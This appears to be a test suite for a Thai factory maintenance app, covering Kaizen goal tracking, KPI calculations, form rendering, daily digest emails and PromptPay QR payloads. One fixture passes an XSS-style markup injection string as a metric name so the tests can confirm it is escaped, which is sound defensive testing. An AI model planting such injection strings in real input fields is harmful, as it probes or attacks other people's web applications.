  const RG = (g, rows) => J(kz.kzEvaluate_(Object.assign({}, BASE, { "ทิศทาง": "ลด", "เป้าก่อนหน้า": 10, "เริ่มวัดเดือน": "2027-01" }, g), rows.map(([m, v, ok]) => ({ "เดือน": m, "ค่า": v, "ผ่าน": ok })), "2027-12-31", 5, true)).proposal;
  p = RG({}, [["2027-04", 11, false], ["2027-05", 15, false]]);
  assert.ok(p && p.kind === "pullback" && p.month === "2027-05" && /เกินเป้ารอบก่อน/.test(p.reason), "รอบ 2: 11 แล้ว 15 (เกินเป้าเดิม 10) → ดึงกลับ");
  assert.strictEqual(RG({}, [["2027-04", 9.5, false], ["2027-05", 9.8, false]]), null, "ยังไม่ถึง 9 แต่ไม่เกิน 10 = กำลังปรับปรุงตามปกติ");
  assert.strictEqual(RG({}, [["2027-04", 11, false]]), null, "เดือนเดียวยังไม่ดึงกลับ");
  p = RG({}, [["2027-04", 11, false], ["2027-05", 8, true]]);
  assert.ok(p && p.kind === "close" && p.month === "2027-05", "เดือนหลังผ่านเป้าใหม่ = เสนอปิดรอบ ไม่ใช่ดึงกลับ");
  assert.ok((RG({}, [["2027-04", 11, false], ["2027-06", 15, false]]) || {}).kind === "pullback", "2 ใน 3 เดือนปฏิทิน (ขาดเดือนกลาง)");
  assert.strictEqual(RG({ "เป้าก่อนหน้า": "" }, [["2027-04", 11, false], ["2027-05", 15, false]]), null, "รอบ 1 ไม่มีเป้ารอบก่อน ไม่ตรวจถอยหลัง");
  p = RG({ "ทิศทาง": "เพิ่ม", "เป้าก่อนหน้า": 90 }, [["2027-04", 85, false], ["2027-05", 80, false]]);
  assert.ok(p && p.kind === "pullback", "ทิศทางเพิ่ม: ต่ำกว่า 90 สองเดือน");
  assert.strictEqual(RG({ "ทิศทาง": "เพิ่ม", "เป้าก่อนหน้า": 90 }, [["2027-04", 92, false], ["2027-05", 93, false]]), null);

  // เป้าที่เข้มขึ้นไม่ได้อีก (ลดถึง 0 · เพิ่มถึง 100%) ต้องไม่เสนอ "เป้าใหม่" ทุกเดือน (วิศวกรที่ดีที่สุดจะถูกนับว่าปฏิเสธข้อเสนอซ้ำ ๆ)
  const three = [["2026-02", true], ["2026-03", true], ["2026-04", true]];
  assert.strictEqual(P(Object.assign({}, FOLLOW, { "ทิศทาง": "ลด", "เป้า": 0, "หน่วย": "ชม." }), three), null, "ลด เป้า 0 เข้มกว่านี้ไม่ได้");
  assert.strictEqual((P(Object.assign({}, FOLLOW, { "ทิศทาง": "ลด", "เป้า": 1, "หน่วย": "ชม." }), three) || {}).kind, "raise", "ลด เป้า 1 ยังเข้มขึ้นได้");
  assert.strictEqual(P(Object.assign({}, FOLLOW, { "ทิศทาง": "เพิ่ม", "เป้า": 100, "หน่วย": "%" }), three), null, "เพิ่ม 100% เข้มกว่านี้ไม่ได้");
  assert.strictEqual((P(Object.assign({}, FOLLOW, { "ทิศทาง": "เพิ่ม", "เป้า": 100, "หน่วย": "ชม." }), three) || {}).kind, "raise", "เพิ่ม 100 ชม. (ไม่ใช่เปอร์เซ็นต์) ยังเสนอได้");
}

/* ═══ Kaizen: ค่าอัตโนมัติจาก KPI (kzSuggest) — ต้องเท่ากับหน้า KPI เพราะเรียกฟังก์ชันเดิม ไม่เขียนสูตรใหม่ ═══ */
{
  const tk = (id, machine, from, to) => ({ ticket_id: id, machine_name: machine, status: STATUS.DONE, created_at: from, completed_at: to });
  sandbox.setMachines([{ name: "A", group: "เครื่องจักรหลัก" }, { name: "B", group: "เครื่องจักรหลัก" }, { name: "C", group: "เครื่องมือ/อุปกรณ์" }]);
  sandbox.setTickets([
    tk("K1", "A", "2026-11-05T08:00:00", "2026-11-05T18:00:00"),        // A หยุด 10 ชม.
    tk("K2", "A", "2026-11-05T10:00:00", "2026-11-05T12:00:00"),        // ซ้อนอยู่ในช่วง K1 → รวมช่วงแล้วยังเป็น 10 ชม. (ใบ 2 ใบ)
    tk("K3", "B", "2026-11-10T08:00:00", "2026-11-11T04:00:00"),        // B หยุด 20 ชม.
    tk("K4", "C", "2026-11-12T08:00:00", "2026-11-12T10:00:00"),        // เครื่องนอกกลุ่มผลิต
  ]);
  sandbox.setPmCaches({ "2026-11": { workHours: 100 } }, {});
  const S = (src, extra) => kzSuggest(src, Object.assign({ month: "2026-11", machine: "A", group: "" }, extra));

  assert.deepStrictEqual([S("ชั่วโมงหยุดเครื่องที่ผูกโปรเจค").value, S("จำนวนครั้งที่เครื่องเสีย").value], [10, 2], "ช่วงที่ซ้อนกันนับเวลาครั้งเดียว (breakdownSpan เดิม) · นับใบ 2 ใบ");
  assert.strictEqual(S("%Breakdown เครื่องที่ผูกโปรเจค").value, 10, "ชั่วโมงหยุด 10 ÷ ชั่วโมงทำงานต่อเครื่อง 100 = 10%");
  assert.strictEqual(S("ชั่วโมงหยุดเครื่องที่ผูกโปรเจค", { machine: "B" }).value, 20);
  // ทั้งโรงงาน: เท่ากับ kpiSummary ที่หน้า KPI เรียกด้วยอาร์กิวเมนต์ชุดเดียวกัน (A 10 + B 20 = 30 ชม. ÷ (100 × 2 เครื่อง) = 15%)
  const tix = [
    tk("K1", "A", "2026-11-05T08:00:00", "2026-11-05T18:00:00"), tk("K2", "A", "2026-11-05T10:00:00", "2026-11-05T12:00:00"),
    tk("K3", "B", "2026-11-10T08:00:00", "2026-11-11T04:00:00"), tk("K4", "C", "2026-11-12T08:00:00", "2026-11-12T10:00:00"),
  ];
  const pm = getPM(2026, "11");
  const kpi = kpiSummary(live(tix).filter((t) => t.created_at.slice(0, 7) === "2026-11"), 72, pm, 30, periodWindow({ year: 2026, month: "11", pm, group: "", all: live(tix) }));
  assert.strictEqual(kpi.breakdownRate, 15);
  assert.strictEqual(S("%Breakdown ทั้งโรงงาน").value, kpi.breakdownRate, "เท่ากับหน้า KPI");
  assert.strictEqual(S("%Breakdown ทั้งโรงงาน", { group: "เครื่องจักรหลัก" }).value, 15, "เลือกกลุ่มเครื่องหลัก (ตัวหารเปลี่ยนตามกลุ่ม)");

  // เดือนที่ไม่มีชั่วโมงทำงาน: ค่า % เป็น null (ไม่ใช่ 0) พร้อมบอกว่าให้ไปกรอกที่ไหน (Review Focus 1)
  let r = S("%Breakdown ทั้งโรงงาน", { month: "2026-12" });
  assert.ok(r.value === null && /ชั่วโมงทำงาน/.test(r.note), r.note);
  r = S("%Breakdown เครื่องที่ผูกโปรเจค", { month: "2026-12" });
  assert.ok(r.value === null && /ชั่วโมงทำงาน/.test(r.note), r.note);
  // เครื่องไม่มีใบเลยในเดือนนั้น: ค่า 0 แต่ต้องมีข้อความเตือนให้ตรวจก่อนยืนยัน (Review Focus 5)
  sandbox.setPmCaches({ "2026-11": { workHours: 100 }, "2026-10": { workHours: 100 } }, {});
  r = S("ชั่วโมงหยุดเครื่องที่ผูกโปรเจค", { month: "2026-10" });
  assert.ok(r.value === 0 && /ไม่มีใบแจ้งซ่อม/.test(r.note), r.note);
  r = S("%Breakdown เครื่องที่ผูกโปรเจค", { month: "2026-10" });
  assert.ok(r.value === 0 && /ไม่มีใบแจ้งซ่อม/.test(r.note), r.note);
  // เครื่องนอกกลุ่มผลิต · กรอกเอง · แหล่งที่ไม่รู้จัก
  r = S("ชั่วโมงหยุดเครื่องที่ผูกโปรเจค", { machine: "C" });
  assert.ok(r.value === null && /ไม่อยู่ในกลุ่มเครื่องผลิต/.test(r.note), r.note);
  assert.deepStrictEqual(JSON.parse(JSON.stringify([S("กรอกเอง"), S("มั่ว")])), [{ value: null, note: "" }, { value: null, note: "" }]);
  sandbox.setTickets([]); sandbox.setMachines([]); sandbox.setPmCaches({}, {});
}

/* ═══ Kaizen: ฟอร์มตั้งเป้า / บันทึกผลวัด (HTML ที่ตัวสร้างฟอร์มคืนมา) ═══ */
{
  assert.deepStrictEqual(JSON.parse(JSON.stringify(kzMonthsOf("2026-11", "2027-02-03"))), ["2026-11", "2026-12", "2027-01"], "เดือนที่วัดได้ = เดือนที่จบแล้ว ข้ามปีได้");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(kzMonthsOf("2026-11", "2026-11-20"))), [], "เดือนปัจจุบันยังวัดไม่ได้");
  const SRC = ["กรอกเอง", "%Breakdown ทั้งโรงงาน", "%Breakdown เครื่องที่ผูกโปรเจค", "ชั่วโมงหยุดเครื่องที่ผูกโปรเจค", "จำนวนครั้งที่เครื่องเสีย"];
  const proj = (machine) => ({ "รหัสโปรเจค": "ENG-P-26-01", "ชื่อโปรเจค": "ลด Downtime", "เครื่องจักร": machine, "ผู้รับผิดชอบ": "วิศวกรหนึ่ง", "สถานะ": "กำลังทำ" });
  const goal = (extra) => Object.assign({ "รหัสรอบ": "ENG-P-26-01#1", "รหัสโปรเจค": "ENG-P-26-01", "รอบ": 1, "ตัวชี้วัด": "Downtime", "หน่วย": "%", "ทิศทาง": "ลด", "แหล่งค่า": SRC[0], "กลุ่มเครื่อง": "", "ค่าก่อนทำ": 15, "เป้า": 10, "เริ่มวัดเดือน": "2026-11", "ระยะ": "กำลังปรับปรุง" }, extra);
  const setup = (machine, g, meas, today, me) => {
    sandbox.setME(me || { name: "วิศวกรหนึ่ง", role: "ENG" });
    sandbox.setMachines([]);
    Object.assign(ENG, { data: { today: today || "2026-12-03", projects: [proj(machine)], tasks: [], people: [], goals: g ? [g] : [], meas: meas || [],
      kz: g ? { "ENG-P-26-01": { goal: g, rounds: 1, last: null, ev: { missing: ["2026-11"], overdue: false, nextDue: "2026-11", proposal: null }, state: "กำลังปรับปรุง" } } : {},
      opts: { kz: { sources: SRC, dirs: ["ลด", "เพิ่ม"], groups: ["", "เครื่องจักรหลัก", "เครื่องจักรรอง"] } } } });
  };
  const gf = (kind) => { ENG.edit = { kind, id: "ENG-P-26-01", project: "" }; return kind === "goal" ? engGoalFormHtml() : engMeasFormHtml(); };

  // ฟอร์มตั้งเป้า: โปรเจคไม่มีเครื่อง → แหล่งรายเครื่องใช้ไม่ได้ พร้อมบอกเหตุผล · ช่องตัวเลขเป็น text (ให้ server ตรวจ "9,5"/"10%")
  let h;
  setup("", null); h = gf("goal");
  assert.ok(/<option disabled>%Breakdown เครื่องที่ผูกโปรเจค<\/option>/.test(h) && /<option disabled>ชั่วโมงหยุดเครื่องที่ผูกโปรเจค<\/option>/.test(h) && /<option disabled>จำนวนครั้งที่เครื่องเสีย<\/option>/.test(h) && /ยังไม่ผูกเครื่องจักร/.test(h), "ไม่มีเครื่อง: แหล่งรายเครื่องปิดใช้");
  assert.ok(/id="engGBase" class="inp" type="text" inputmode="decimal"/.test(h) && /id="engGTarget" class="inp" type="text" inputmode="decimal"/.test(h) && /id="engGGrpWrap" class="sm:col-span-2 hidden"/.test(h), "ช่องตัวเลขเป็น text/decimal · กลุ่มเครื่องซ่อนเมื่อไม่ใช่ %Breakdown ทั้งโรงงาน");
  assert.ok(/id="engSave"/.test(h) && /ปิดโดยไม่บันทึก/.test(h));
  setup("UV 1", null); h = gf("goal");
  assert.ok(!/<option disabled>/.test(h) && !/ยังไม่ผูกเครื่องจักร/.test(h), "มีเครื่อง: เลือกได้ครบ");
  // รอบที่มีผลวัดแล้ว: แก้ทิศทาง/แหล่งค่าไม่ได้ · เลือก %Breakdown ทั้งโรงงานแล้วเห็นกลุ่มเครื่อง
  setup("UV 1", goal(), [{ "รหัสโปรเจค": "ENG-P-26-01", "รอบ": 1, "เดือน": "2026-11", "ค่า": 9 }]); h = gf("goal");
  assert.ok(/<select id="engGDir" class="inp" disabled>/.test(h) && /<select id="engGSrc" class="inp" disabled>/.test(h) && /มีผลวัดแล้ว/.test(h), "มีผลวัด: ทิศทาง/แหล่งค่าล็อก");
  setup("UV 1", goal({ "แหล่งค่า": SRC[1], "กลุ่มเครื่อง": "เครื่องจักรหลัก" })); h = gf("goal");
  assert.ok(!/id="engGGrpWrap" class="sm:col-span-2 hidden"/.test(h) && /<option value="เครื่องจักรหลัก" selected>/.test(h), "แหล่ง %Breakdown ทั้งโรงงาน: เห็นกลุ่มเครื่องที่เลือกไว้");
  // ไม่ใช่เจ้าของโปรเจค (วิศวกรคนอื่น): อ่านอย่างเดียว บอกเหตุผล ไม่มีปุ่มบันทึก · ข้อความผู้ใช้ถูก escape
  setup("UV 1", goal({ "ตัวชี้วัด": "\"><img src=x onerror=1>" }), [], "2026-12-03", { name: "วิศวกรสอง", role: "ENG" }); h = gf("goal");
  assert.ok(/แก้ไม่ได้/.test(h) && /วิศวกรหนึ่ง/.test(h) && !/id="engSave"/.test(h) && /id="engGMetric"[^>]* disabled/.test(h), "คนอื่นอ่านอย่างเดียว");
  assert.ok(!/<img src=x/.test(h) && /&quot;&gt;&lt;img/.test(h), "ชื่อตัวชี้วัดต้อง escape");

  // ฟอร์มวัดผล: เดือนที่วัดได้ + ป้ายวัดแล้ว/ยังไม่วัด · ค่าเริ่มต้น = เดือนที่ค้างเก่าสุด · เดือนแรกยังไม่จบ = บอกไม่มีเดือนให้วัด
  setup("UV 1", goal(), [], "2027-01-03"); h = gf("meas");
  assert.ok(/<option value="2026-11" selected>2026-11 — ยังไม่วัด<\/option>/.test(h) && /<option value="2026-12">2026-12 — ยังไม่วัด<\/option>/.test(h) && /เป้า ≤ 10 %/.test(h) && /id="engMValue" class="inp" type="text" inputmode="decimal"/.test(h), "เดือนที่ค้างเก่าสุดถูกเลือก: " + h.slice(0, 400));
  setup("UV 1", goal(), [{ "รหัสโปรเจค": "ENG-P-26-01", "รอบ": 1, "เดือน": "2026-11", "ค่า": 9 }], "2027-01-03"); h = gf("meas");
  assert.ok(/2026-11 — วัดแล้ว 9<\/option>/.test(h), "เดือนที่วัดแล้วแสดงค่า");
  setup("UV 1", goal(), [], "2026-11-20"); h = gf("meas");
  assert.ok(/ยังไม่มีเดือนที่วัดได้/.test(h) && !/id="engSave"/.test(h), "เดือนแรกยังไม่จบ");
  setup("UV 1", null); h = gf("meas");
  assert.ok(/ยังไม่มีเป้าหมาย/.test(h) && !/id="engSave"/.test(h), "ไม่มีเป้า = ให้ตั้งเป้าก่อน");
  Object.assign(ENG, { data: null, edit: null }); sandbox.setME(null);
}

/* ═══ Kaizen: แท็บติดตาม · แถบข้อเสนอรอยืนยัน · แนวโน้ม SVG · ป้ายนับ ═══ */
{
  // แนวโน้ม: จุดผ่าน = วงทึบ จุดไม่ผ่าน = วงโปร่ง (ไม่พึ่งสีอย่างเดียว) · เส้นเป้าประ · ข้อมูลน้อย/ค่าเท่ากันต้องไม่ NaN
  const pts = [{ m: "2026-12", v: 9, ok: true }, { m: "2027-01", v: 11, ok: false }, { m: "2027-02", v: 8, ok: true }];
  let sp = kzSpark(pts, 10, "ลด");
  assert.ok(/<svg[^>]*role="img"[^>]*aria-label="[^"]*เป้า 10/.test(sp) && (sp.match(/<circle/g) || []).length === 3 && (sp.match(/kz-pt-bad/g) || []).length === 1 && /kz-target/.test(sp) && !/NaN|Infinity/.test(sp), "แนวโน้ม 3 จุด: " + sp);
  assert.ok(/ยังไม่มีผลวัด/.test(kzSpark([], 10, "ลด")) && !/<svg/.test(kzSpark([], 10, "ลด")));
  assert.ok(!/NaN|Infinity/.test(kzSpark([{ m: "2027-01", v: 5, ok: true }], 5, "ลด")) && !/NaN|Infinity/.test(kzSpark([{ m: "a", v: 5, ok: true }, { m: "b", v: 5, ok: true }, { m: "c", v: 5, ok: true }], 5, "ลด")), "จุดเดียว/ค่าเท่ากันหมด ไม่หารศูนย์");

  const SRC0 = "กรอกเอง";
  const mkp = (id, owner, status) => ({ "รหัสโปรเจค": id, "ชื่อโปรเจค": "โปรเจค " + id, "เครื่องจักร": "UV 1", "ผู้รับผิดชอบ": owner, "สถานะ": status || "เสร็จ" });
  const mkg = (id, dir, target, round, phase, metric) => ({ "รหัสรอบ": id + "#" + round, "รหัสโปรเจค": id, "รอบ": round, "ตัวชี้วัด": metric || "Downtime", "หน่วย": "%", "ทิศทาง": dir, "แหล่งค่า": SRC0, "กลุ่มเครื่อง": "", "ค่าก่อนทำ": 15, "เป้า": target, "เริ่มวัดเดือน": "2026-11", "ระยะ": phase });
  const ev = (missing, overdue, proposal) => ({ missing, overdue, nextDue: missing[0] || "2027-03", proposal });
  const kz = {
    "P1": { goal: mkg("P1", "ลด", 10, 1, "ติดตามผล", "<b>X</b>"), rounds: 1, last: { "เดือน": "2027-02", "ค่า": 8, "ผ่าน": true }, ev: ev([], false, { kind: "raise", month: "2027-02", reason: "อยู่ในเป้า 3 เดือนติด (2026-12 ถึง 2027-02)" }), state: "รอยืนยัน" },
    "P2": { goal: mkg("P2", "ลด", 5, 1, "กำลังปรับปรุง"), rounds: 1, last: null, ev: ev(["2027-01", "2027-02"], true, null), state: "ค้างวัด" },
    "P3": { goal: mkg("P3", "เพิ่ม", 95, 2, "กำลังปรับปรุง"), rounds: 2, last: { "เดือน": "2027-02", "ค่า": 80, "ผ่าน": false }, ev: ev([], false, { kind: "pullback", month: "2027-02", reason: "ถอยหลัง: เกินเป้ารอบก่อน (90) 2 เดือนติด (2027-01, 2027-02)" }), state: "รอยืนยัน" },
    "P4": { goal: mkg("P4", "ลด", 10, 1, "ติดตามผล"), rounds: 1, last: { "เดือน": "2027-02", "ค่า": 9, "ผ่าน": true }, ev: ev([], false, null), state: "ติดตามผล" },
  };
  const me = (name, role) => sandbox.setME({ name, role });
  const load = () => Object.assign(ENG, { kzf: "all", data: { today: "2027-03-03", tasks: [], people: [], kzDismissed: 2, goals: [], kz,
    projects: [mkp("P1", "วิศวกรหนึ่ง"), mkp("P2", "วิศวกรหนึ่ง", "กำลังทำ"), mkp("P3", "วิศวกรสอง"), mkp("P4", "วิศวกรหนึ่ง")],
    meas: [{ "รหัสโปรเจค": "P1", "รอบ": 1, "เดือน": "2026-12", "ค่า": 9, "ผ่าน": "ผ่าน" }, { "รหัสโปรเจค": "P1", "รอบ": 1, "เดือน": "2027-01", "ค่า": 9, "ผ่าน": "ผ่าน" }, { "รหัสโปรเจค": "P1", "รอบ": 1, "เดือน": "2027-02", "ค่า": 8, "ผ่าน": "ผ่าน" }],
    opts: { kz: { sources: [], dirs: [], groups: [] } } } });

  // แถบข้อเสนอ: เจ้าของโปรเจคเห็นปุ่มยืนยัน/ไม่ดำเนินการ · เป้าใหม่เสนอเข้มกว่าเดิม 1 หน่วย แก้ได้ · คนอื่นเห็นแต่รอเจ้าของ
  me("วิศวกรหนึ่ง", "ENG"); load();
  let h = engProposalHtml("P1");
  assert.ok(/data-kzact="confirm" data-kzpid="P1" data-kzkind="raise"/.test(h) && /ยืนยันเป้าใหม่/.test(h) && /id="kzT-P1"[^>]*value="9"/.test(h) && /data-kzdis="P1"/.test(h) && /id="kzDis-P1" class="hidden"/.test(h) && /id="kzR-P1"/.test(h) && /อยู่ในเป้า 3 เดือนติด/.test(h), "ข้อเสนอเป้าใหม่ (ลด 10 → เสนอ 9)");
  assert.ok(/id="kzT-P3"[^>]*value="96"/.test(engProposalHtml("P3")) === false, "คนอื่น (P3 ของวิศวกรสอง) ไม่มีช่องเป้าใหม่/ปุ่ม");
  h = engProposalHtml("P3");
  assert.ok(!/data-kzact/.test(h) && /รอวิศวกรเจ้าของโปรเจค \(วิศวกรสอง\)/.test(h) && /ถอยหลัง/.test(h), "ไม่ใช่เจ้าของ: เห็นเหตุผล ไม่มีปุ่ม");
  me("ผู้จัดการ", "LEAD");
  h = engProposalHtml("P3");
  assert.ok(/ยืนยันดึงกลับทบทวน/.test(h) && /data-kzkind="pullback"/.test(h) && !/id="kzT-/.test(h), "ผู้จัดการกดแทนได้ · ดึงกลับไม่มีช่องเป้าใหม่");
  assert.strictEqual(engProposalHtml("P2"), "", "ไม่มีข้อเสนอ = ว่าง");
  // เป้าใหม่ทิศทางเพิ่ม/ค่าเล็ก
  kz.P3.ev.proposal = { kind: "raise", month: "2027-02", reason: "x" };
  assert.ok(/id="kzT-P3"[^>]*value="96"/.test(engProposalHtml("P3")), "เพิ่ม 95 → เสนอ 96");
  kz.P3.goal["ทิศทาง"] = "ลด"; kz.P3.goal["เป้า"] = 0.5;
  assert.ok(/id="kzT-P3"[^>]*value="0.45"/.test(engProposalHtml("P3")), "ลด 0.5 ห้ามเสนอเป็นลบ → 0.45");
  kz.P3.goal["ทิศทาง"] = "เพิ่ม"; kz.P3.goal["เป้า"] = 95; kz.P3.ev.proposal = { kind: "pullback", month: "2027-02", reason: "ถอยหลัง: เกินเป้ารอบก่อน (90) 2 เดือนติด (2027-01, 2027-02)" };
  // ป้ายชื่อปุ่มตามชนิด/รอบ
  kz.P4.ev.proposal = { kind: "close", month: "2027-02", reason: "ผลวัดเดือน 2027-02 ผ่านเป้า" };
  assert.ok(/ยืนยันปิดโปรเจค — ได้ตามเป้า/.test(engProposalHtml("P4")));
  kz.P4.goal["รอบ"] = 2;
  assert.ok(/ยืนยันถึงเป้ารอบ 2/.test(engProposalHtml("P4")) && !/ยืนยันปิดโปรเจค/.test(engProposalHtml("P4")));
  kz.P4.ev.proposal = { kind: "resume", month: "2027-02", reason: "x" };
  assert.ok(/ยืนยันกลับสู่ติดตามผล/.test(engProposalHtml("P4")));
  kz.P4.ev.proposal = null; kz.P4.goal["รอบ"] = 1;

  // หน้าแท็บ: การ์ดสรุป 5 ใบ · ตารางการ์ดบนมือถือ · แนวโน้ม · ข้อความผู้ใช้ escape · ปุ่มบันทึกผลเฉพาะที่แก้ได้ · กรอง "ต้องทำ"
  me("วิศวกรหนึ่ง", "ENG"); load();
  h = engKzHtml();
  const cards = [...h.matchAll(/<p class="stat-label">([^<]+)<\/p><p class="stat-num">(\d+)<\/p>/g)].map((m) => m[1] + "=" + m[2]);
  assert.deepStrictEqual(cards, ["โปรเจคที่ติดตามอยู่=4", "ค้างวัดผล=1", "รอยืนยัน=2", "ข้อเสนอที่ถูกปฏิเสธ=2", "รอบ Kaizen สะสม=5"], "การ์ดสรุป: " + cards.join(" | "));
  assert.ok(/<table class="w-full text-sm as-cards">/.test(h) && /data-label="สถานะ"/.test(h) && /class="badge rd-t-bad">ค้างวัด</.test(h) && /class="badge rd-t-lab">รอยืนยัน</.test(h) && /<svg/.test(h), "ตารางการ์ด + ป้ายสถานะเป็นข้อความ + แนวโน้ม");
  assert.ok(!/<b>X<\/b>/.test(h) && /&lt;b&gt;X&lt;\/b&gt;/.test(h), "ชื่อตัวชี้วัดต้อง escape");
  assert.ok(/data-engmeas="P2"/.test(h) && !/data-engmeas="P3"/.test(h), "ปุ่มบันทึกผลวัดเฉพาะโปรเจคที่แก้ได้ (P3 เป็นของวิศวกรสอง)");
  assert.ok(/<th class="th">ผู้รับผิดชอบ<\/th>/.test(h) && /data-label="ผู้รับผิดชอบ">วิศวกรสอง</.test(h), "ตารางมีคอลัมน์ผู้รับผิดชอบ — ผู้จัดการเห็นว่าใครค้าง");
  me("ผู้จัดการ", "LEAD");
  assert.ok(/ENG-?P3|P3 · โปรเจค P3 \(วิศวกรสอง\)/.test(engProposalHtml("P3", true)), "แถบข้อเสนอบอกชื่อเจ้าของโปรเจคเมื่อแสดงหัว");
  me("วิศวกรหนึ่ง", "ENG");
  assert.ok(/ค้าง 2027-01, 2027-02/.test(h), "วัดครั้งถัดไป: ระบุเดือนที่ค้าง");
  ENG.kzf = "todo"; h = engKzHtml();
  assert.ok(/data-kzopen="P1"/.test(h) && /data-kzopen="P2"/.test(h) && /data-kzopen="P3"/.test(h) && !/data-kzopen="P4"/.test(h), "ตัวกรอง 'ต้องทำ' ตัด P4 ที่ติดตามปกติ");
  // ป้ายนับ = ค้างวัด + รอยืนยัน · ไม่มีข้อมูล = 0
  assert.strictEqual(engNavCount(), 3);
  ENG.data = null;
  assert.strictEqual(engNavCount(), 0);
  Object.assign(ENG, { data: null, edit: null, kzf: "all" }); sandbox.setME(null);
}

/* ═══ เมลรายวันต้องอ่านชื่อของที่ส่งซ่อมภายนอกทุกใบ ไม่ใช่เฉพาะที่เลยกำหนด ═══
   nudgeAssignees เตือนตอนเลยกำหนดซึ่งสายไปแล้ว ฉบับนี้คือตัวที่ทำให้มีคนโทรตามก่อน */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.cfg_ = (k, d) => d;
  gas.ticketLink_ = () => "";
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: (d) => {
    const q = (n) => String(n).padStart(2, "0");
    return `${q(d.getDate())}/${q(d.getMonth() + 1)}/`;
  } };

  const sent = [];
  gas.sendMail_ = (to, subj, body) => sent.push(body);

  const soon = new Date(Date.now() + 5 * 864e5).toISOString();
  const past = new Date(Date.now() - 3 * 864e5).toISOString();

  gas.rowsToObjects_ = () => [
    { ticket_id: "O1", machine_name: "Cut", status: "ส่งซ่อมภายนอก",
      vendor: "ร้านลับคม", expect_back: soon, created_at: soon },
    { ticket_id: "O2", machine_name: "Die", status: "ส่งซ่อมภายนอก",
      vendor: "", expect_back: past, created_at: past },
    { ticket_id: "D1", machine_name: "Saw", status: "ซ่อมเสร็จสมบูรณ์", created_at: past },
  ];
  gas.dailyDigest();
  const body = sent[0];
  assert.ok(body.indexOf("O1") > -1, "ยังไม่ถึงกำหนดก็ต้องรายงานความคืบหน้า");
  assert.ok(body.indexOf("ร้านลับคม") > -1, "ต้องบอกว่าของอยู่ที่ใคร ไม่งั้นไม่รู้จะโทรหาใคร");
  assert.ok(body.indexOf("เลยกำหนดรับคืนมา 3 วัน") > -1, "เลยกำหนดต้องบอกเป็นจำนวนวัน");
  assert.ok(body.indexOf("ยังไม่ได้ระบุผู้รับซ่อม") > -1);
  assert.ok(body.indexOf("D1") === -1, "ใบที่ปิดแล้วต้องไม่อยู่ในสรุปงานค้าง");
}

/* ═══ เลี้ยงเบียร์ช่าง — ประเภทใหม่ในชีตความคิดเห็นใบเดิม ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.SpreadsheetApp = { flush: () => {} };
  /* pmBuildSchedule_ ถือล็อกตอนเขียนแล้ว กันสองคนกางตารางพร้อมกันแล้วเขียนทับกัน */
  gas.LockService = { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) };
  gas.writeAudit_ = () => {};
  gas.sendMail_ = () => {};
  gas.cfg_ = (k, d) => d;

  const rows = [];
  gas.writeFeedback_ = (r) => rows.push(r);

  // ไม่ต้องเลือกแผนก — เป็นการขอบคุณ ไม่ใช่เรื่องร้องเรียนที่ต้องตามกลับไปหาต้นเรื่อง
  gas.apiSendFeedback({ type: "เลี้ยงเบียร์ช่าง", subject: "ช่างตั้ม", detail: "ขอบคุณครับ", dept: "" });
  assert.strictEqual(rows.length, 1);
  assert.strictEqual(rows[0].subject, "ช่างตั้ม", "ชื่อช่างต้องอยู่ในช่องเรื่อง ไม่งั้นนับยอดรายคนไม่ได้");

  // ประเภทอื่นยังต้องเลือกแผนกเหมือนเดิม
  assert.throws(() => gas.apiSendFeedback({ type: "ชมเชย", subject: "ดีมาก", dept: "" }), /แผนก/);
  // ประเภทมั่ว ๆ ยังถูกปฏิเสธ การเปิดรับเบียร์ต้องไม่เปิดรับทุกอย่าง
  assert.throws(() => gas.apiSendFeedback({ type: "อะไรก็ได้", subject: "x", dept: "ผลิต" }), /ประเภท/);
  // เลือกช่างไม่ครบต้องบอกให้ตรงเรื่อง ไม่ใช่ "กรุณากรอกหัวข้อเรื่อง"
  assert.throws(() => gas.apiSendFeedback({ type: "เลี้ยงเบียร์ช่าง", subject: "" }), /เลือกช่าง/);
}

/* ═══ QR พร้อมเพย์ — คนตั้งค่าพิมพ์เบอร์ ไม่ได้ไปแคปรูป QR มาวาง ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);

  // ชุดทดสอบมาตรฐานของ CRC-16/CCITT-FALSE — ผิดแม้แต่บิตเดียวธนาคารปฏิเสธทั้งใบ
  assert.strictEqual(gas.crc16_("123456789"), "29B1");

  const pp = gas.promptPayPayload_;
  const phone = pp("0812345678");
  // ค่าที่ธนาคารเช็คจริงคือ CRC ท้ายสุดต้องตรงกับที่คำนวณจากทุกตัวอักษรก่อนหน้า
  assert.strictEqual(gas.crc16_(phone.slice(0, -4)), phone.slice(-4));

  /* อ่าน payload กลับเป็น tag-length-value แบบเดียวกับที่แอปธนาคารอ่าน
     เช็คด้วยการค้นหาข้อความตรง ๆ ไม่พอ เพราะตัวเลขสองหลักไปโผล่ซ้ำในค่าของ tag อื่นได้ */
  const tlv = (str) => {
    const out = {};
    for (let i = 0; i + 4 <= str.length; ) {
      const id = str.slice(i, i + 2), n = Number(str.slice(i + 2, i + 4));
      out[id] = str.slice(i + 4, i + 4 + n);
      i += 4 + n;
    }
    return out;
  };
  const tags = tlv(phone);
  assert.strictEqual(tags["00"], "01", "เวอร์ชันของรูปแบบ");
  assert.strictEqual(tags["01"], "11", "QR ต้องใช้ซ้ำได้ ไม่ใช่ครั้งเดียวจบ");
  assert.strictEqual(tags["53"], "764", "สกุลเงินบาท");
  assert.strictEqual(tags["58"], "TH");
  assert.strictEqual(tags["54"], undefined, "ต้องไม่ผูกยอดเงิน — คนโอนพิมพ์เองว่าจะเลี้ยงเท่าไหร่");
  assert.strictEqual(tlv(tags["29"])["00"], "A000000677010111", "AID ของพร้อมเพย์");
  assert.strictEqual(tlv(tags["29"])["01"], "0066812345678", "เบอร์ต้องตัด 0 หน้าแล้วเติม 0066");

  // เครื่องหมายขีดที่คนพิมพ์ติดมาต้องไม่ทำให้พัง
  assert.strictEqual(pp("081-234-5678"), phone);
  assert.strictEqual(tlv(tlv(pp("1234567890123"))["29"])["02"], "1234567890123", "เลขบัตรประชาชน");
